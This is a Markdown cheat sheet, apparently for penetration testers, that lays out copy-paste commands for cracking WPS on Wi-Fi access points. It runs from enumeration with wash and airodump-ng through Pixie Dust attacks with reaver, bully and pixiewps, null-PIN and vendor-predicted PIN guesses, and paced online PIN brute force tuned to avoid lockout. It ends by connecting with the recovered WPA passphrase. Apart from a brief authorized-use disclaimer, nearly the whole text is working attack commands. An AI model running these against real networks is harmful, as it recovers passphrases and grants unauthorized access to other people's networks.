# Wi-Fi WPS Command Arsenal — `godmode-wps`

Exhaustive, copy-paste set across the four WPS paths: **Pixie Dust** (offline, try first), **null-PIN**, **predicted/vendor-default PIN**, and **online PIN brute** (last resort). Authorized/owned-lab only; attack only sanctioned BSSIDs. Heavy WPS hammering can crash fragile routers — go gently and only in scope. WPS is a WPA/WPA2-era feature — **not** present on WPA3-SAE.

Legend: `wlan0mon` = monitor iface, `wlan0` = managed iface, `<BSSID>` = AP MAC, `<CH>` = channel.

---

## 1. Enumerate WPS-capable APs

```bash
sudo wash -i wlan0mon                         # BSSID | Ch | RSSI | WPS Version | WPS Locked | ESSID
sudo wash -i wlan0mon -5                       # include 5 GHz
sudo wash -i wlan0mon -j                        # JSON output for scripting
# airodump cross-check (WPS column + vendor OUI feeds PIN prediction)
sudo airodump-ng --wps --manufacturer -c <CH> --bssid <BSSID> wlan0mon
# Locked: Yes blocks ONLINE brute; Pixie Dust (single exchange) may still work.
# Prefer WPS 1.0 and some 2.0 APs with Locked=No for online brute.
```

## 2. Pixie Dust (offline — try first)

```bash
# reaver drives the WPS exchange AND runs pixiewps automatically
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -K 1 -vvv
#   -K 1 : attempt Pixie Dust;  on success reaver prints PIN then WPA PSK
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -K 1 -vvv -N -S   # -N no-NACK, -S small DH (faster on some APs)

# bully equivalent (kimocoder fork maintained)
sudo bully -b <BSSID> -c <CH> -d wlan0mon       # -d = pixie-dust mode

# manual: reaver -vvv prints PKE, PKR, E-Hash1, E-Hash2, AuthKey, E-Nonce, R-Nonce -> solve offline
pixiewps -e <PKE> -r <PKR> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce>
pixiewps -e <PKE> -r <PKR> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce> --mode 1,2,3,4 --force
```

## 3. Clientless / no monitor mode (OneShot)

```bash
# OneShot runs Pixie Dust, online brute, and PIN prediction through wpa_supplicant — no airmon needed.
sudo python3 oneshot.py -i wlan0 -b <BSSID> -K          # -K = pixie dust
sudo python3 oneshot.py -i wlan0 -b <BSSID>             # interactive: offers prediction + brute
sudo python3 oneshot.py -i wlan0 --pbc                  # try push-button (PBC) if an open window exists
```

## 4. Null-PIN (near-zero cost)

```bash
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p '' -vvv   # some firmware accepts an empty external-registrar PIN
```

## 5. Predicted / vendor-default PIN

```bash
# many vendors derive the default PIN from the BSSID/serial (ComputePIN, EasyBox, Arcadyan, D-Link...)
# compute likely PINs from the BSSID, then try a short list before any full brute:
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p <PREDICTED_PIN> -vvv
# generator tools: wps-pin / WPSpin / OneShot's built-in prediction; feed the first few candidates
# a correct guess is INSTANT and dodges lockout — always cheaper than the 11k online grind
```

## 6. Online PIN brute (last resort — resumable)

```bash
# exploits split-half validation: AP confirms first 4 digits (distinct NACK), then brute last 3 (+checksum) => ~11,000 worst case
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -vvv
#   -d <sec>   delay between attempts (reduce lockouts)
#   -t <sec>   receive timeout
#   -l <sec>   lockout wait when the AP rate-limits
#   -r <x>:<y> sleep y after x attempts (pace to avoid lockout)
#   -N         don't send NACK packets (some APs)
#   --dh-small / -S  small DH keys (faster on some APs)
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -d 15 -l 300 -r 3:60 -vvv
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -vvv          # re-run: reaver asks "Restore previous session for <BSSID>? [n/Y]"
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -s <file>.wpc  # -s/--session=<file>: restore a specific session file
sudo bully -b <BSSID> -c <CH> -B wlan0mon               # bully online brute alternative
```

## 7. Lockout handling

```bash
# reaver (t6x fork) saves <BSSID>.wpc under its config dir (typically /etc/reaver on Kali packages,
# /usr/local/etc/reaver for source builds) and offers to restore it on the next run; there is no --restore flag.
# Some APs auto-unlock after minutes/hours; others stay locked until reboot. Respect it — don't hammer.
# Pixie Dust is immune to most lockout (single transaction) — fall back to it if brute locks out.
```

## 8. Proving impact (safe)

```bash
# on success reaver/bully print the WPS PIN and the WPA PSK:
#   [+] WPS PIN: 'xxxxxxxx'
#   [+] WPA PSK: '<recovered>'
nmcli dev wifi connect "<ESSID>" password "<RECOVERED_PSK>"   # authorized connect to prove impact
nmcli con down "<ESSID>"                                       # disconnect; do not reconfigure the AP
# KEY REPORTING POINT: a recovered PIN means changing the passphrase alone does NOT fix it —
#   the PIN path persists until WPS is disabled.
```
